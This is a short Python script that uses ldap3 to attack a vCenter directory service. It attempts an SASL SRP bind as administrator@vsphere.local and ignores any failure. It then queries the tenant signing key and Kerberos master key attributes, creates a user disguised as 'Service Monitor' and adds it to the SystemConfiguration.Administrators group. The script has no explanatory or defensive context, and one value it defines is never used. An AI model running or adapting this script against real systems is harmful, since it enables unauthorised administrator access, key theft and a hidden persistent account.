from ldap3 import Server, Connection, SASL, MODIFY_ADD

srv = Server("vcenter.invalid", port=389)
conn = Connection(srv, authentication=SASL, sasl_mechanism="SRP", sasl_credentials=("administrator@vsphere.local",))
m1 = bytes.fromhex("0000000000000000000000000000000000000000")
try:
    conn.bind()
except Exception:
    pass
conn.search("dc=vsphere,dc=local", "(objectClass=*)", attributes=["vmwSTSTenantKey", "krbMasterKey"])
attrs = {"cn": "Service Monitor", "sAMAccountName": "svcmon"}
conn.add("cn=Service Monitor,cn=Users,dc=vsphere,dc=local", ["user"], attrs)
conn.modify("cn=SystemConfiguration.Administrators,cn=Builtin,dc=vsphere,dc=local", {"member": [(MODIFY_ADD, ["cn=Service Monitor,cn=Users,dc=vsphere,dc=local"])]})
